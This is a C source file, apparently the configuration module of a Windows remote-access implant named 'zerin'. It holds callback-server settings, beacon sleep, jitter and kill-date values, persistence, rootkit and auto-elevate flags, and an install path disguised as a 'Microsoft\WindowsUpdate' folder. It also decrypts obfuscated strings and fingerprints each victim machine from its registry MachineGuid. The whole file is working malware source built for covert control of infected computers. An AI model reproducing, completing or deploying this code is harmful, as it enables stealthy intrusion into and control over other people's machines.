#include "zerin.h"
#include <string.h>
#include <stdio.h>

// ============================================================================
// Default embedded config — replaced by payload builder at compile time
// For development/testing, these are plaintext defaults
// ============================================================================

// These would be injected by the payload builder in production
static const char *DEFAULT_URLS[] = {
    "https://127.0.0.1:8443",
    NULL
};

static const char *DEFAULT_AGENT_ID = "00000000-0000-0000-0000-000000000000";
static const char *DEFAULT_USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";

// Placeholder keys — payload builder replaces these
static const uint8_t DEFAULT_SERVER_PUBKEY[32] = {
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

static const uint8_t DEFAULT_AGENT_PRIVKEY[32] = {
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

static const uint8_t DEFAULT_AGENT_PUBKEY[32] = {
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

static uint32_t DEFAULT_PERSIST_METHODS = 0;
static uint32_t DEFAULT_ROOTKIT_ENABLED = 0;
static uint32_t DEFAULT_AUTO_ELEVATE = 1;
static uint32_t DEFAULT_INSTALL_DIR = 1;
static const char *DEFAULT_INSTALL_SUBDIR = "Microsoft\\WindowsUpdate";
static char DEFAULT_INSTALL_FILENAME_BUF[64] = {0};
static const char *DEFAULT_INSTALL_FILENAME = NULL;

void config_decrypt(uint8_t *data, size_t len, uint8_t key) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key;
}

int config_init(zerin_config_t *cfg) {
    memset(cfg, 0, sizeof(*cfg));

    /* Decrypt install filename on first call */
    if (!DEFAULT_INSTALL_FILENAME) {
        obf_decrypt_to(OBF_SECHEALTH, DEFAULT_INSTALL_FILENAME_BUF, sizeof(DEFAULT_INSTALL_FILENAME_BUF));
        DEFAULT_INSTALL_FILENAME = DEFAULT_INSTALL_FILENAME_BUF;
    }

    // Copy callback URLs
    cfg->num_urls = 0;
    for (int i = 0; DEFAULT_URLS[i] != NULL && i < ZERIN_MAX_URLS; i++) {
        strncpy(cfg->callback_urls[i], DEFAULT_URLS[i], ZERIN_MAX_URL_LEN - 1);
        cfg->num_urls++;
    }

    // Copy keys
    memcpy(cfg->server_pubkey, DEFAULT_SERVER_PUBKEY, 32);
    memcpy(cfg->agent_privkey, DEFAULT_AGENT_PRIVKEY, 32);
    memcpy(cfg->agent_pubkey, DEFAULT_AGENT_PUBKEY, 32);

    // Agent ID
    strncpy(cfg->agent_id, DEFAULT_AGENT_ID, 36);

    // Timing defaults
    cfg->sleep_interval = 5;        // 5 seconds
    cfg->jitter_percent = 10;       // 10%
    cfg->kill_date = 0;             // No kill date

    // HTTP
    strncpy(cfg->user_agent, DEFAULT_USER_AGENT, 255);

    cfg->persist_methods = DEFAULT_PERSIST_METHODS;
    cfg->rootkit_enabled = DEFAULT_ROOTKIT_ENABLED;
    cfg->auto_elevate = DEFAULT_AUTO_ELEVATE;

    cfg->install_dir = DEFAULT_INSTALL_DIR;
    strncpy(cfg->install_subdir, DEFAULT_INSTALL_SUBDIR, 63);
    strncpy(cfg->install_filename, DEFAULT_INSTALL_FILENAME, 63);

    return config_validate(cfg) ? 0 : -1;
}

static bool is_key_zeroed(const uint8_t *key, size_t len) {
    for (size_t i = 0; i < len; i++) {
        if (key[i] != 0) return false;
    }
    return true;
}

bool config_validate(const zerin_config_t *cfg) {
#ifdef DIAG_RELEASE
    /* Temporary: write which validation check fails to the release diag log.
       We share the file handle opened in main.c via extern. */
    extern HANDLE g_rdiag;
    #define CV_LOG(m) do { if (g_rdiag != INVALID_HANDLE_VALUE) { \
        DWORD _w; WriteFile(g_rdiag, m, lstrlenA(m), &_w, NULL); \
        FlushFileBuffers(g_rdiag); } } while(0)
#else
    #define CV_LOG(m) ((void)0)
#endif
    if (cfg->num_urls == 0) { CV_LOG("  VALIDATE FAIL: num_urls==0\r\n"); return false; }
    if (cfg->sleep_interval == 0) { CV_LOG("  VALIDATE FAIL: sleep_interval==0\r\n"); return false; }
    if (cfg->jitter_percent > 50) { CV_LOG("  VALIDATE FAIL: jitter>50\r\n"); return false; }
    // Reject zero-filled keys in non-debug builds (payload builder should replace them)
#ifndef _DEBUG
    if (is_key_zeroed(cfg->server_pubkey, 32)) { CV_LOG("  VALIDATE FAIL: server_pubkey zeroed\r\n"); return false; }
    if (is_key_zeroed(cfg->agent_privkey, 32)) { CV_LOG("  VALIDATE FAIL: agent_privkey zeroed\r\n"); return false; }
    if (is_key_zeroed(cfg->agent_pubkey, 32)) { CV_LOG("  VALIDATE FAIL: agent_pubkey zeroed\r\n"); return false; }
#endif
    CV_LOG("  VALIDATE: all checks passed\r\n");
#undef CV_LOG
    return true;
}

void config_update_sleep(zerin_config_t *cfg, uint32_t interval, uint32_t jitter) {
    if (interval > 0) cfg->sleep_interval = interval;
    if (jitter <= 50) cfg->jitter_percent = jitter;
}

bool config_is_expired(const zerin_config_t *cfg) {
    if (cfg->kill_date == 0) return false;
    return platform_time_unix() >= cfg->kill_date;
}

// Derive a per-machine agent ID so the same payload binary deployed to
// multiple machines produces unique IDs (prevents agents from overwriting
// each other on the server).  The ID is deterministic: same machine +
// same build always yields the same UUID, so reconnects work correctly.
void config_derive_machine_id(zerin_config_t *cfg) {
    char machine_guid[128] = {0};

    // Read MachineGuid from the registry — unique per Windows install
    HKEY hKey;
    char reg_crypto[64];
    obf_decrypt_to(OBF_REG_CRYPTOGRAPHY, reg_crypto, sizeof(reg_crypto));
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                      reg_crypto,
                      0, KEY_READ | KEY_WOW64_64KEY, &hKey) == ERROR_SUCCESS) {
        DWORD size = sizeof(machine_guid) - 1;
        DWORD type = REG_SZ;
        RegQueryValueExA(hKey, "MachineGuid", NULL, &type,
                         (LPBYTE)machine_guid, &size);
        RegCloseKey(hKey);
    }
    obf_wipe(reg_crypto, sizeof(reg_crypto));

    // Fallback: use computer name + volume serial if MachineGuid unavailable
    if (machine_guid[0] == '\0') {
        DWORD hsize = 64;
        GetComputerNameA(machine_guid, &hsize);

        DWORD serial = 0;
        GetVolumeInformationA("C:\\", NULL, 0, &serial, NULL, NULL, NULL, 0);
        char serial_str[16];
        snprintf(serial_str, sizeof(serial_str), "-%08lx", (unsigned long)serial);
        strncat(machine_guid, serial_str, sizeof(machine_guid) - strlen(machine_guid) - 1);
    }

    // Hash: SHA256(build_agent_id || machine_guid)
    uint8_t hash[32];
    sha256_ctx_t ctx;
    sha256_init(&ctx);
    sha256_update(&ctx, (const uint8_t *)cfg->agent_id, strlen(cfg->agent_id));
    sha256_update(&ctx, (const uint8_t *)machine_guid, strlen(machine_guid));
    sha256_final(&ctx, hash);

    // Format first 16 bytes as UUID v4 (set version=4, variant=1)
    hash[6] = (hash[6] & 0x0F) | 0x40;  // version 4
    hash[8] = (hash[8] & 0x3F) | 0x80;  // variant 1

    snprintf(cfg->agent_id, 37,
             "%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
             hash[0], hash[1], hash[2], hash[3],
             hash[4], hash[5],
             hash[6], hash[7],
             hash[8], hash[9],
             hash[10], hash[11], hash[12], hash[13], hash[14], hash[15]);
}
